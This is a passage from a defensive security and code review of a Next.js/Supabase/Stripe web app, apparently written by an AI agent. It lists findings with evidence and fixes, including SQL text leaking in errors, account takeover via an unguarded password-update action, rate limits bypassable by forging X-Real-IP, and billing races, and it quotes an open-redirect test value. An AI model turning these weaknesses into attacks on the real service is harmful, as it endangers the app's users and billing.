- Impact: Platform jobs run on a customer's Google credentials and quota. If that customer revokes access, the sync fails at random.
- Fix: Use the owner's account (`isOwnerEmail` profile) or a dedicated service credential.
- Confidence: confirmed.

#### T1-API-14 · low · OpenTelemetry SDK starts even with no ingestion key

- File: instrumentation-node.ts:18-25, 56-61
- Evidence: `signozToken` defaults to `""`, the endpoint defaults to `https://ingest.eu.signoz.cloud:443`, and `sdk.start()` runs anyway, in dev too. It exports traces and metrics every 60 s without auth. The shutdown handler uses `console.error` (eslint-disabled).
- Impact: Useless outbound traffic and error noise. In dev, local secrets in URLs go to a third-party endpoint (rejected, but still sent).
- Fix: `if (signozToken === "") return;` before creating the SDK. Use `logger`.
- Confidence: confirmed.

#### T1-API-15 · low · `/api/status` is dead code that reports invented uptime numbers

- File: app/api/status/route.ts:28-61, 86-98, 118-147, 230-243
- Evidence: Nothing in app/, components/, lib/ or hooks/ calls `/api/status`. The only reference is the auth-bypass list in lib/supabase/middleware.ts:129, and `app/status/status-content.tsx` uses `getHealthStatusAction`. With no `UPTIME_ROBOT_API_KEY`, and on any error, it returns hardcoded "99.95%"-style uptimes with `status: "operational"`.
- Impact: A public endpoint that reports fake operational stats, which breaks the "no invented numbers" rule, and extra surface.
- Fix: Delete the route and its entry in the middleware bypass list.
- Confidence: confirmed.

#### T1-API-16 · info · `middleware.ts` is deprecated in Next 16 (renamed to `proxy.ts`); stale matcher exclusions

- File: middleware.ts:1-20
- Evidence: The installed Next (`node_modules/next/dist/build/index.js`) prints the deprecation with "npx @next/codemod@canary middleware-to-proxy". The matcher excludes `monitoring` ("Sentry tunnel route"), but next.config.mjs and package.json have no Sentry. The comment is in Arabic (code comments must be English).
- Fix: Run the codemod to rename to `proxy.ts`, drop the `monitoring` exclusion, and translate the comment.
- Confidence: confirmed.

#### T1-API-17 · info · Middleware skips the auth check and session refresh entirely for `/dashboard/settings?error=token_expired|google_disconnected`

- File: lib/supabase/middleware.ts:54-63
- Evidence: `if (isSettingsPage && hasErrorParam) return NextResponse.next(...)` runs before any Supabase client exists. `isSettingsPage` uses `path.includes("/dashboard/settings")`. The `(dashboard)/layout.tsx:26` server guard still redirects anonymous users, so this is not an auth bypass, but the session cookie is not refreshed on that page.
- Fix: Remove the early return (the loop it guarded is handled in the layout), or move it after `getUser()`.
- Confidence: confirmed (layout guard verified).

#### T1-API-18 · info · Convention breaks in reviewed files

- app/api/chat/route.ts is 1391 lines (limit 400) with several functions over 50 lines (`POST` ~480, `generateResponseWithFallback` ~220). Its `onFinish` swallows all errors (`catch { // Silent fail }`, line 830), so a failed `trackAIUsage` silently gives free usage.
- `any`-typed JSON with no type: business-autocomplete/route.ts:47 (`const data = await response.json()`), sync-google-categories/route.ts:89,133.
- Hardcoded English UI/data strings: home `softwareSchema` offer descriptions (app/page.tsx:64,71) duplicate pricing from `PRO_PRICING`/plan config by hand. Webhook email HTML is English-only (webhooks/stripe/route.ts:518-538). The webhook logs `email` (PII) at info/error (546-554).
- `NEXT_PUBLIC_GOOGLE_MAPS_API_KEY` is used as a server fallback for Places (venue-check:147, autocomplete:25). A public browser key should not be the server key.

## API · Verified OK

- Stripe webhook: the signature is verified on the raw body with `constructEvent`. It returns 500 if the secret is missing and 400 on a missing or bad signature. Subscription state is always re-fetched from Stripe (`syncSubscription`), so stale or out-of-order events cannot resurrect a cancelled subscription. Duplicate live subscriptions are detected and cancelled. Only `active|trialing|past_due` grants a paid tier. `incomplete*` is ignored.
- Webhook routes are excluded from the middleware matcher (the body is not consumed) and from the auth check.
- `/auth/supabase` `next` param: `sanitizeInternalPath` rejects anything not starting with `/` or starting with `//`. It normalizes via `new URL(path, "https://nnh.local")` and returns only path+search+hash (so `/\evil.com` becomes `/`). The redirect is always `${getAppUrl()}${next}`. No open redirect.
- `/auth/callback` (Google): the OAuth state nonce is compared with `crypto.timingSafeEqual` against an httpOnly cookie scoped to `/auth/callback` and cleared on every exit. `nextPath` from state goes through `resolveGoogleOAuthNextPath` → `sanitizeInternalPath`. Error values are URL-encoded via `appendQueryParam`/`encodeURIComponent`.
- Internal sync route: the API key is compared with `timingSafeEqual` after a length check. The user path requires `isOwnerEmail` (exact `admin@nnh.ae`). Region and language are allow-listed. 500s return a fixed message.
- Chat (`/api/chat`): requires `supabase.auth.getUser()`. `locationId` is checked via `fetchLocationContext` (`account.profileId !== userId` → 404, and only `isLiveOnGoogle`). The chat is loaded with `and(eq(chats.id), eq(chats.userId, userId))`, so another user's chatId yields a new chat, not a leak. Location mismatch is rejected. Learned patterns and memory run only for the authorized location id. Every tool call goes through `authorizeToolInput` (lib/ai/tools/access.ts), which checks location/review/notification/pattern/KB-entry ownership and pins to the active location. The `photoId` tool is scoped by `media.locationId` (lib/ai/tools/posts.ts:57-61). The quota (`assertQuota`) and per-user rate limit (30/min) run before any AI work. Usage is counted only when an answer was produced. `consumeStream()` makes onFinish run on client disconnect.
- Public chat: Zod body schema with a 200 KB body cap, 2000-char last message and ≤200 messages. History comes from the DB (only the last user message is trusted). No tools. Roles from the DB are limited to user/assistant.
- Semantic search: auth, then `assertFeature("semanticSearch")`, then per-user rate limit, then a Zod schema. The underlying actions are `createSafeAction` with `ctx.helpers.verifyLocationOwnership` (app/actions/embeddings.ts:51, 232).
- Inngest: `serve()` from `inngest/next` with the client built without `isDev` or a hardcoded signing key, so signature checking follows `INNGEST_SIGNING_KEY`. All 19 exported functions are registered.
- Middleware: private prefixes `/dashboard`, `/onboarding`, `/preview`. Non-bypassed `/api/*` returns 401 JSON. `(dashboard)/layout.tsx` re-checks the user server-side (defense in depth).
- error.tsx / global-error.tsx hide `error.message` in production (they show only the digest).
- The theme `<script>` in layout.tsx is a static string with no user input. JSON-LD uses static data.
- sitemap.ts lists only public pages, with ar/en alternates.

## API · Files reviewed

- app/api/chat/route.ts — 1391 lines — read fully
- app/api/chat/public/route.ts — 459 lines — read fully
- app/api/webhooks/stripe/route.ts — 624 lines — read fully
- app/api/health/route.ts — 291 lines — read fully
- app/api/status/route.ts — 244 lines — read fully
- app/api/semantic-search/route.ts — 271 lines — read fully
- app/api/places/venue-check/route.ts — 214 lines — read fully
- app/api/places/business-autocomplete/route.ts — 73 lines — read fully
- app/api/internal/sync-google-categories/route.ts — 188 lines — read fully
- app/api/inngest/route.ts — 122 lines — read fully
- app/auth/callback/route.ts — 123 lines — read fully
- app/auth/supabase/route.ts — 30 lines — read fully
- middleware.ts — 20 lines — read fully
- instrumentation.ts — 5 lines — read fully
- instrumentation-client.ts — 4 lines — read fully
- instrumentation-node.ts — 61 lines — read fully
- app/layout.tsx — 166 lines — read fully
- app/page.tsx — 107 lines — read fully
- app/error.tsx — 170 lines — read fully
- app/global-error.tsx — 142 lines — read fully
- app/not-found.tsx — 78 lines — read fully
- app/providers.tsx — 45 lines — read fully
- app/robots.ts — 22 lines — read fully
- app/sitemap.ts — 183 lines — read fully
- app/globals.css — 26 lines — read fully
- Supporting files traced (read-only): lib/supabase/middleware.ts, lib/supabase/route-access.ts, lib/auth/redirect-utils.ts, lib/google/oauth-state.ts, lib/rate-limit.ts, lib/billing/subscription-sync.ts, lib/ai/tools/access.ts, lib/chat/chat-request-messages.ts, lib/config/owner.ts, lib/inngest/client.ts, the googleCategories schema, hooks/use-widget-chat.ts (sessionId), the undici OTel instrumentation source.

## API · Could not verify

- Whether the Railway edge overwrites a client-supplied `X-Real-IP` (decides how bad T1-API-4 is). Needs a live request.
- Whether `SIGNOZ_INGESTION_KEY` and `INNGEST_SIGNING_KEY` are set in production (env not readable from here).
- The exact Drizzle 0.45 error message format for T1-API-7, and how `manualPlanUntil` grants are applied for T1-API-10 (lib/billing-gate.ts not traced).
- Whether Places Details with `reviews`/`opening_hours` fields bills at the Atmosphere/Contact SKU (cost estimate in T1-API-4 is approximate).
- Nothing was run (no tests, no live requests); every finding comes from reading the code.

# Part ACTA

# ACTA — app/actions owner/\* + account/auth/billing/public actions

Repo: /Users/nabel/.friday/worktrees/nnh-ai-studio-6124192d @ cfb4b8e6. Read-only review.

## ACTA · Findings

#### T1-ACTA-1 · medium · Every unexpected DB error returns the raw SQL text and its parameters to the browser

- File: lib/safe-action.ts:376-377 (used by every action in this part and every other createSafeAction / createPublicAction)
- Evidence:
  ```ts
  // Generic Error - return message as-is
  return { success: false, error: error.message, requestId, timestamp };
  ```
  drizzle-orm 0.45.4 wraps every failed query in `DrizzleQueryError extends Error` whose message is `Failed query: ${query}\nparams: ${params}` (node_modules/drizzle-orm/errors.js:12). Because it is an `Error`, it hits the "return message as-is" branch before the pg-code mapping at :382-417 is ever reached. `localizeErrorState` (:278) only swaps known English strings, so the SQL passes through untouched.
  The same branch also returns other internal messages straight to the client, e.g. `throw new Error(\`Failed to delete authentication user: ${deleteAuthError.message}\`)` (lib/account/delete-account.ts) and Stripe SDK error messages from app/actions/stripe.ts:192 / :326.
- Impact: any action whose query fails (constraint violation, timeout, bad uuid cast) shows the user the table and column names and the bound values. Those values can include other rows' ids, emails, or tokens when the query touched them. This is an information leak, and the user sees an unreadable error.
- Fix: in `handleServerError`, return `error.message` only for `UserFacingError` and the billing errors. For any other `Error`, return a generic localized "Something went wrong (ref: requestId)". The full error is already logged at :213 / :270. Check whether any UI depends on raw messages: grep callers that compare `result.error ===` to literal non-UserFacingError strings, e.g. `"RATE_LIMITED"`, `"CONTACT_EMAIL_FAILED"` in contact.ts:50,70 and public-chat.ts:53. Turn those into `UserFacingError` or `code`s first.
- Confidence: confirmed (code path). The exact message shape was checked in node_modules.

#### T1-ACTA-2 · medium · `updatePasswordAction` lets any logged-in session change the password with no current password and no rate limit

- File: app/actions/auth.ts:148-164
- Evidence:
  ```ts
  export const updatePasswordAction = createPublicAction(updatePasswordSchema, async (input, ctx) => {
    const { error } = await ctx.supabase.auth.updateUser({ password: input.password });
  ```
  It is meant for the reset-link (recovery) session (caller: components/auth/reset-password-form.tsx). But it does not check that the session is a recovery session, and it is an exported server action. Any normal session cookie can call it. Compare `changePasswordAction` (app/actions/account-security.ts:49-111), which requires `currentPassword`, re-verifies it with signInWithPassword, and rate limits 5/15 min. `updatePasswordAction` skips all three.
- Impact: someone with a stolen or borrowed session (shared computer, XSS, leaked cookie) can set a new password and take the account over permanently. This defeats the current-password check that account-security.ts was built to enforce. Other sessions are not revoked.
- Fix: in `updatePasswordAction`, require a recovery session. Check the session AMR / `aal` for `recovery` or `otp`, or set a short-lived httpOnly flag in the `/auth/supabase` recovery callback and check it here. Otherwise route through `changePasswordAction`. Add `checkRateLimitOrThrow(user.id, "auth")`. Also turn on Supabase "Secure password change" (requires recent login) as a second line.
- Confidence: needs verification of the Supabase project's "Secure password change / reauthentication" setting. If it is on, Supabase itself rejects non-recent sessions and the impact drops to low. The code path is confirmed.

#### T1-ACTA-3 · medium · Sign-up has no app-side rate limit or bot check, and echoes Supabase errors

- File: app/actions/auth.ts:186-242 (also loginAction :75-77)
- Evidence: `signupAction` calls `ctx.supabase.auth.signUp(...)` with no `checkRateLimitOrThrow`. Login and forgot-password do have one (:65, :107). Errors are rethrown verbatim: `if (error) { throw new Error(error.message); }` (:200-202 and :75-77).
- Impact: (a) A script can create unlimited auth users and trigger confirmation emails to arbitrary addresses (email bombing, sender-reputation damage). The only brake is Supabase's project-wide email quota, so the bot also blocks real customers' confirmation emails. (b) The verbatim messages ("User already registered" when confirmations are off, "Email not confirmed" on login) let anyone check which emails have accounts. forgotPasswordAction (:116-126) is deliberately careful about this.
- Fix: add `checkRateLimitOrThrow(\`signup:ip:${clientIp}\`, "auth")`, keyed like loginAction, plus an email key. Map Supabase auth errors to one generic message ("Check your email to continue" for sign-up, "Invalid email or password" for login).
- Confidence: confirmed for the missing limit. The enumeration message depends on the Supabase "Confirm email" setting (needs verification in the dashboard).

#### T1-ACTA-4 · medium · Account deletion is not atomic: Stripe is cancelled and Google tokens revoked before the DB delete, and a failed auth delete leaves a half-deleted user

- File: lib/account/delete-account.ts (called only from app/actions/delete-account.ts:58)
- Evidence: the order is (a) cancel every Stripe subscription, (b) POST each refresh token to `oauth2.googleapis.com/revoke`, (c) remove avatar, (d) `db.transaction` deleting profile data, then (e) `adminClient.auth.admin.deleteUser(userId)`. If (d) throws (any FK that is not ON DELETE CASCADE, a timeout), the user keeps the account, but the subscription is cancelled and the stored Google tokens are already dead. Sync then fails silently and the user is downgraded at the webhook. If (e) fails after (d) committed, the action throws `Failed to delete authentication user: …` (also leaked per T1-ACTA-1). The user can still log in, to an account with no profile row, and the UI reports failure although the data is gone.
  Also, the revoke call never checks `response.ok`: `await fetch(".../revoke", {...}); logger.info({ action: "deleteAccount_revokeGoogleTokenSuccess" ...})`. A 400 from Google is logged as success.
- Impact: a customer who retries after a transient failure can lose their subscription and Google connection without losing the account, or the reverse. The deletion audit log can say "revoked" when it was not.
- Fix: run the DB transaction first, or mark `profiles.isDeleted = true` first as a tombstone. Then do the external side effects (Stripe cancel, Google revoke, auth delete) as an idempotent Inngest job with retries, keyed on the userId. Check `res.ok` on revoke. Return a neutral message to the client.
- Confidence: confirmed (code order). Whether a non-cascading FK exists today is in "Could not verify".

#### T1-ACTA-5 · medium · Checkout can create two Stripe customers or two subscriptions for one profile

- File: app/actions/stripe.ts:66-90, 117-170
- Evidence: `getOrCreateCustomerId` reads `profiles.stripeCustomerId` and, if empty, calls `stripe.customers.create` and writes it back, with no lock and no Stripe idempotency key. A double click or two tabs runs it twice and creates two customers; the last write wins. The duplicate-subscription guard only looks at `status: "active"`, `limit: 1`, on the current stored customer (:136-140). It does not see `trialing` / `past_due` / `incomplete` subscriptions, or subscriptions on the other customer.
- Impact: a user can end up with two paid subscriptions (double billing). Or the subscription can sit on a customer that the Billing portal (`createPortalSession` uses the stored id, :300-308) never shows, so the user cannot cancel it themselves.
- Fix: pass `idempotencyKey: \`customer:${profileId}\``to`customers.create`. Write with `UPDATE … WHERE stripe_customer_id IS NULL RETURNING`and re-read on conflict. List subscriptions with`status: "all"`and block any not in`canceled`/`incomplete_expired`.
- Confidence: needs verification. Whether the Stripe webhook (app/api/webhooks/stripe/route.ts) reconciles a second customer by `metadata.profileId` decides how bad the portal case is. The race itself is confirmed in code.

#### T1-ACTA-6 · medium · Owner "System Health" runs `npx tsc` / `npx eslint`, and optionally `npm run build`, inside the live production container

- File: app/actions/owner/owner-health.ts:84-112, 114-116, 176-181, 259-276, 432-457
- Evidence:
  ```ts
  const result = await runCommand("npx tsc --noEmit 2>&1", 60000);
  ... runCommand("npx eslint . --ext .ts,.tsx --quiet --format json 2>/dev/null || true", 60000);
  ... const buildCheck = await runCommand("npm run build 2>&1 | tail -50", 120000);
  ```
  The build runs when `skipBuild` is not true and no `.next/**/build-manifest.json` is newer than 24h (`find .next -name 'build-manifest.json' -mmin -1440`). Production runs `node .next/standalone/server.js` from the build dir (railway.toml). After a day of uptime the manifest is older than 24h. The UI passes `skipBuild: true` (app/(dashboard)/dashboard/owner/health/page.tsx:66), but the action accepts `skipBuild` omitted or false from any owner call.
- Impact: (a) Every click runs a full type-check and a lint of the repo on the serving instance: 60s+ of CPU and multi-GB memory on a single-instance app. That risks OOM or a restart and latency for all customers. (b) If the build path runs, `npm run build` rewrites `.next` under the running server and can break it (outage). (c) In a pruned prod image, `npx` may download packages from the npm registry at runtime.
- Fix: delete the tsc/eslint/build checks from the runtime action; they belong in CI (`scripts/ultimate-check.sh`). Keep the env/DB/Redis checks. Remove the `child_process` import. Drop `skipBuild` from the schema.
- Confidence: confirmed (code). Real memory impact not measured.

#### T1-ACTA-7 · low · Owner check relies only on the email string; no confirmed-email or user-id pin

- File: lib/config/owner.ts (`isOwnerEmail`), used by all 17 owner actions (app/actions/owner/\*.ts)
- Evidence: `return OWNER_EMAILS.includes(email as ...)`. The email comes from `supabase.auth.getUser()` (lib/safe-action.ts:170-174), which is server-verified, so it is not client-spoofable. The match is exact and case-sensitive (GoTrue stores emails lower-cased, so "Admin@nnh.ae" cannot sneak in). But `email_confirmed_at` is not checked, and nothing ties ownership to a fixed `user.id` or `app_metadata.role`. During an email change GoTrue keeps the old email until confirmation, so that path is safe. The remaining risk is an unconfirmed sign-up with `admin@nnh.ae` while "Confirm email" is off, if that auth user were ever deleted.
- Impact: low today, because admin@nnh.ae already exists, so sign-up with it fails. It is fragile if the owner account is ever recreated.
- Fix: also require `user.email_confirmed_at != null`, or better, check `user.app_metadata.role === "owner"` (only settable with the service role) or a pinned owner user id in env.
- Confidence: confirmed (code). Supabase project settings not verified.

#### T1-ACTA-8 · low · Public widget summary endpoint is rate-limited only by the caller-chosen sessionId, and session ids come from Math.random

- File: app/actions/public-chat.ts:158-207; id generation in hooks/use-widget-chat.ts:61-67
- Evidence: `checkRateLimitByKey("widget", sessionId !== "" ? sessionId : "anonymous")`. There is no IP key, unlike `submitHandoffRequestAction` (:45-51), which keys on IP too. The schema has no `.max()` on sessionId (:31-33). It returns the last 10 messages and the full last user message for any sessionId. The ids are `"xxxxxxxx-...".replace(/[xy]/g, () => (Math.random()*16)|0 ...)`, which is not a CSPRNG.
- Impact: a script gets an unlimited number of DB lookups (new sessionId each call, so the limit never triggers) and can read any widget conversation whose id it knows. Guessing a 122-bit id remotely is not practical, so this is mainly cost/abuse. Conversations can hold visitor PII.
- Fix: add the IP key as in the handoff action. Add `.max(100)` to `conversationSummarySchema.sessionId`. Use `crypto.randomUUID()` in the hook.
- Confidence: confirmed.

#### T1-ACTA-9 · low · IP-keyed limits trust `x-real-ip` from the request

- File: lib/rate-limit.ts:280-292; used by loginAction (auth.ts:62-68), sendContactMessageAction (contact.ts:44-51), submitHandoffRequestAction (public-chat.ts:45-51), logClientErrorAction (log-client-error.ts:41-44)
- Evidence: `const realIp = request.headers.get("x-real-ip")?.trim(); if (realIp ...) return realIp;`
- Impact: if Railway's edge passes a client-supplied `X-Real-IP` through instead of overwriting it, every IP limit can be bypassed by sending a random header. That would allow unlimited contact-form emails to support@nnh.ae, unlimited client-error log lines (each up to ~18 KB) into SigNoz, and login brute force (still key-bound per email).
- Fix: confirm Railway overwrites `X-Real-IP`. If not, use the Railway-specific header or the rightmost XFF hop only.
- Confidence: needs verification (send a request with a forged `X-Real-IP` to production and log what `getClientIp` sees).

#### T1-ACTA-10 · low · `updateSubscriptionQuantityAction` accepts any quantity and does not check subscription state

- File: app/actions/stripe.ts:197-260 → lib/billing/subscription-quantity.ts
- Evidence: schema `quantity: z.number().int().min(1).max(500)`. There is no check against the live location count, the subscription `status`, or that `items.data[0]` is the Pro price. `profiles.paidLocations` is written right away, before Stripe's webhook. The UI only ever sends `paidLocations + 1` (billing-section.tsx:131), but a direct call can lower it to 1.
- Impact: lowering below the live count is corrected later by the `customer.subscription.updated` webhook → `rebalancePausedLocations` (webhooks/stripe/route.ts:381). Until then the user runs more locations than they pay for. A `past_due` / cancelled-at-period-end subscription can also be resized.
- Fix: reject `quantity < live location count` (or call `rebalancePausedLocations` right after). Require `subscription.status` to be `active` or `trialing`. Match the item by `STRIPE_PRICE_IDS`.
- Confidence: confirmed (code). The webhook delay was not measured.

#### T1-ACTA-11 · low · `forgotPasswordAction` is limited per target email only

- File: app/actions/auth.ts:103-128
- Evidence: `await checkRateLimitOrThrow(input.email.toLowerCase(), "auth");`. There is no IP key.
- Impact: one client can send reset emails to any number of different addresses (5 each per 15 min), which eats the shared Supabase email quota. Anyone can also block a specific user's password reset by burning their 5-per-15-min bucket.
- Fix: add a second per-IP bucket, like loginAction.
- Confidence: confirmed.

#### T1-ACTA-12 · low · Client-error sink lets anonymous callers write arbitrary multi-line text into the error log

- File: app/actions/log-client-error.ts:37-60
- Evidence: public action, 100/min per IP. It logs `` `[ClientError] ${input.context ?? "unknown"}: ${input.error}` `` via `logError`, with stack/componentStack up to 8000 chars each and no newline stripping.
- Impact: log noise and forged error lines in SigNoz, about 1.8 MB/min per IP (unbounded if T1-ACTA-9 holds). Alerting on error rate can be triggered at will.
- Fix: use the `strict` bucket (10/min), strip CR/LF from `error`/`context`, and tag the entry `source: "client"` so alerts can filter it.
- Confidence: confirmed.

#### T1-ACTA-13 · info · Exported "use server" helpers reachable as public endpoints though meant for internal callers

- File: app/actions/auth.ts:257-335 (`handleGoogleCallbackAction`)
- Evidence: its only caller is app/auth/callback/route.ts, which checks the OAuth state/nonce. As an export of a "use server" file it is also a server action any logged-in client can call with a raw `code`, skipping the state/nonce check. Next's Origin check blocks cross-site calls, so this is not a CSRF hole, but the nonce guarantee lives only in the route.
- Fix: move it to a non-"use server" module (e.g. lib/google/oauth-callback.ts) and import it from the route.
- Confidence: confirmed.

#### T1-ACTA-14 · info · Dead / misleading code

- app/actions/notification-settings.ts:124-128: both ternary arms return `["email"]`, so the existing-row check is dead. `urgentReviews`/`newReviews` arrays have no `.max()`.
- app/actions/auth.ts:35-37, stripe.ts:28-30, notification-settings.ts:33-35: `verifyOwnership(userId) { return Boolean(userId); }` checks nothing; it exists only to satisfy the pre-push grep. Harmless but misleading.
- app/actions/owner/plan-grants.ts:148-158: `revokePlanAction` does not check the affected row count. If a checkout lands between `loadTarget` and the update, it logs "Manual plan revoked" and returns success while nothing changed.
- app/actions/owner/owner-health.ts:1233-1247: `generate-review-embeddings` reports `affected` as the count of all reviews without embeddings across all tenants, but it sends `app/sync.all` with the owner's own `userId` (scope not verified). :1305-1310 / :1332-1337 call `inngest.send` once per location in a loop instead of one batched array send.
- lib/account/delete-account.ts: the Stripe customer object (name, email, address) is never deleted; only subscriptions are cancelled. This may matter for GDPR erasure.

#### T1-ACTA-15 · info · Project rules: file/function size, sequential queries, hardcoded strings

- app/actions/owner/diagnostics.ts is 2066 lines and owner-health.ts is 1396 lines (rule: < 400). Each diagnostic action is a single 100-300 line function (rule: < 50).
- Independent count queries run one after another instead of with `Promise.all`: diagnostics.ts:201-207, 582-586, 1376-1383, 1427-1440, 1533-1538, 1569-1577, 1898-1902, 1943-1952; owner-health.ts:918-927 (6 counts), 942-1106.
- User-visible English strings are returned from actions without next-intl: all diagnostic/health `message`/`error` texts (owner-only UI); auth.ts:85,125,161,238,331,444 `message` fields; stripe.ts:295-297; contact/public-chat error codes. They are only partly covered by `localizeActionError`.
- app/actions/account-profile.ts:28: `base64Data` has no `.max()` (the body limit is 8 MB per next.config, and the decoded size is checked at :132). The image content is not checked against `mimeType`.

## ACTA · Verified OK

- All 17 owner actions (all-locations 1, plan-grants 3, diagnostics 7, owner-health 6) call `isOwnerEmail(ctx.user.email)` / `assertOwner` as the first statement, before any DB or external call. The email comes from server-side `supabase.auth.getUser()` (safe-action.ts:170-182), not from client input.
- plan-grants: input is Zod-validated (uuid, enum plan, 1-1000 locations, date regex). `normalizeGrant` caps it at 3 years ahead and rejects past or impossible dates. The grant write re-checks `stripeSubscriptionId IS NULL` in the WHERE clause, so a concurrent Stripe checkout wins. Soft-deleted profiles are excluded. Who granted what is logged.
- Stripe checkout: the price id comes from server config (`STRIPE_PRICE_IDS`), not the client. The client picks only the interval and an optional minimum quantity (≤100). The customer id is always read from the caller's own profile row. The portal `returnPath` goes through `sanitizeInternalPath` (rejects `//`, non-`/`, returns only pathname+search+hash), so there is no open redirect.
- `signInWithGoogleAction`: `nextPath` is sanitized. The login hint comes only from the user's own account rows. The nonce cookie is httpOnly with a 10-minute lifetime. `getDevRequestOrigin` returns null outside development.
- Account deletion requires an authenticated session plus a typed email matching the session email (trimmed, case-insensitive) and is rate-limited. It cancels Stripe subscriptions (by customer and by stored id) and stops if Stripe fails. It revokes Google refresh tokens unless shared with another profile or demo. It removes avatars and deletes the auth user.
- `changePasswordAction`: re-verifies the current password with a non-persisting client and is rate-limited per user.
- Tenant-scoped actions: keyword-preferences (get/save) and profile-save call `verifyLocationOwnership`. location-settings `deleteLocationAction` calls `verifyLocationOwnership(id, {allowNotLive:true})` before reading or deleting. profile-picker `importGoogleProfilesAction` calls `verifyAccountOwnership` for every accountId and re-validates the selection against a fresh Google listing and plan room. removed-locations and location-claim-conflicts filter by `ctx.user.id`. `disconnectGoogleAccounts(ctx.user.id, accountId)` is scoped by user. `restoreRemovedLocationAction` checks the plan cap (`canAddLocation`) before restoring. subscription.ts strips `profileId` before returning.
- account-profile: the profile id comes from the session only. The avatar path is `avatars/${user.id}.ext`, and the mime type is enum-limited (no SVG).
- contact.ts and public-chat handoff: every user field is escaped with `escapeHtml` before going into the email HTML. Fields are length-capped. IP-based limits are in place (subject to T1-ACTA-9).
- No `any`, no `console.*` in any reviewed file.

## ACTA · Files reviewed

- lib/safe-action.ts — 420 lines — read fully
- app/actions/owner/all-locations.ts — 45 lines — read fully
- app/actions/owner/diagnostics.ts — 2066 lines — read fully (1-500, 500-1049, 1050-1568, 1569-2066)
- app/actions/owner/owner-health.ts — 1396 lines — read fully (1-480, 480-938, 939-1396)
- app/actions/owner/plan-grants.ts — 170 lines — read fully
- app/actions/auth.ts — 600 lines — read fully
- app/actions/account-security.ts — 112 lines — read fully
- app/actions/delete-account.ts — 65 lines — read fully
- app/actions/account-profile.ts — 244 lines — read fully
- app/actions/stripe.ts — 329 lines — read fully
- app/actions/subscription.ts — 19 lines — read fully
- app/actions/contact.ts — 75 lines — read fully
- app/actions/public-chat.ts — 208 lines — read fully
- app/actions/log-client-error.ts — 61 lines — read fully
- app/actions/keyword-preferences.ts — 67 lines — read fully
- app/actions/profile-save.ts — 33 lines — read fully
- app/actions/location-claim-conflicts.ts — 38 lines — read fully
- app/actions/removed-locations.ts — 166 lines — read fully
- app/actions/profile-picker.ts — 163 lines — read fully
- app/actions/location-settings.ts — 166 lines — read fully
- app/actions/notification-settings.ts — 186 lines — read fully
- Traced (read-only, as far as needed): lib/config/owner.ts, lib/billing/manual-plan.ts, lib/rate-limit.ts, lib/account/delete-account.ts, lib/account/password.ts, lib/billing/subscription-quantity.ts, lib/billing/portal-return.ts, lib/auth/redirect-utils.ts, lib/email/layout.ts (escapeHtml), hooks/use-widget-chat.ts:55-135, app/api/webhooks/stripe/route.ts:360-385 & 590-615, billing-section.tsx:115-145, railway.toml, next.config (bodySizeLimit 8mb), node_modules/drizzle-orm/errors.js.

## ACTA · Could not verify

- Supabase project auth settings: "Confirm email", "Secure password change / reauthentication", and email rate limits. These decide the final severity of T1-ACTA-2, T1-ACTA-3 and T1-ACTA-7. They need dashboard access.
- Whether Railway overwrites a client-supplied `X-Real-IP` (T1-ACTA-9). This needs a live request.
- Full FK `ON DELETE` coverage for the `profiles` → `google_accounts` → `locations` tree. The multi-line `.references(..., { onDelete })` in lib/db/schema.ts was not traced table by table. If any FK lacks cascade, `deleteAccountForUser` fails mid-way (T1-ACTA-4).
- Whether the Stripe webhook links a second Stripe customer to the profile via `metadata.profileId` (T1-ACTA-5).
- Scope of the `app/sync.all` handler when called with the owner's `userId` from `fixDataIntegrityAction` (T1-ACTA-14).
- Supabase Storage RLS on the `avatars` bucket (account-profile upload/remove run with the user's JWT).

# Part ACTB

# ACTB — app/actions (knowledge-base, attributes, reviews, chat, agent tools, embeddings, posts, insights, media, templates, sync, brand DNA, search, auto-reply, AI description/reply, optimize-template, bulk thanks, listings, analytics/**, assistant-reports/**)

Commit cfb4b8e6. Read-only review.

## ACTB · Findings

#### T1-ACTB-1 · medium · Semantic-search cache is shared between review search and knowledge-base search

- File: app/actions/embeddings.ts:238-259, 302-326 (reviews); 365-386, 433-457 (knowledge base)
- Evidence: Both actions look up and write `semanticSearchCache` keyed only by `(locationId, queryHash)`: `eq(semanticSearchCache.locationId, locationId), eq(semanticSearchCache.queryHash, queryHash)`, and both return `cachedResult[0].results as ReviewSearchResult[]` / `as KnowledgeBaseSearchResult[]`. The table has no "type" column; its unique index is `(location_id, query_hash)` (lib/db/schema.ts:992-1006). `generateQueryHash` is `sha256(query)` (lib/ai/embeddings.ts:154-156). Both actions are called from app/api/semantic-search/route.ts:126-140 by `type`. The key also ignores `limit` and `threshold`.
- Impact: Within one hour, searching "parking" in reviews and then in the knowledge base (or the other way round) returns the other kind's rows cast to the wrong type: wrong results, missing `question`/`answer` fields in the UI/API. A search with `limit: 1` or a high threshold is served to later `limit: 50` searches. Same tenant only (no cross-tenant leak, since `locationId` is in the key and ownership is checked first).
- Fix: Add the search kind (and limit/threshold) to the hash, e.g. `generateQueryHash(\`reviews:${limit}:${threshold}:${query}\`)`/`kb:…`, or add a `kind` column to the unique index.
- Confidence: confirmed

#### T1-ACTB-2 · medium · Monthly AI/post quotas are check-then-act; parallel requests exceed the plan limit

- File: app/actions/posts.ts:147-160, 255-358, 398-496; app/actions/ai-reply.ts:31-69; app/actions/optimize-template.ts:101-160; app/actions/agent-tool-actions.ts:169-191; app/actions/assistant-reports/ai-loaders.ts:43,88 + factory.ts:125-127; action-plan-loader.ts:44; monthly-loader.ts:35
- Evidence: `assertQuota` (lib/billing-gate.ts:88-105) only reads `entitlements.remaining[quota]`; usage is the count of `ai_usage_log` rows (app/data/subscription.ts:105-133). Every action above calls `assertQuota`, then does the slow model/Google call, and only afterwards writes the usage row via `trackAIUsage` (e.g. posts.ts:351 after `generateText`; posts.ts:160 `recordPostPublish` after `publishLocalPost`; factory.ts:126 after the report insert). Nothing reserves a unit or locks.
- Impact: A Free user with 1 remaining `aiPostWritesPerMonth`/`postsPerMonth`/`aiReportsPerMonth`/`aiRepliesPerMonth` can fire N requests in parallel (multiple tabs, scripted server-action calls) and all pass the gate → N paid model calls / N Google posts beyond the plan. Billing leak and cost exposure.
- Fix: Reserve before the call: in one transaction take `pg_advisory_xact_lock(hashtext(userId||quota))`, re-count, insert a pending usage row; delete it on failure. Or a per-user in-flight lock in `assertQuota` callers.
- Confidence: confirmed (code path); exploit not run

#### T1-ACTB-3 · medium · Google writes are not idempotent: a double submit publishes two posts / uploads two photos

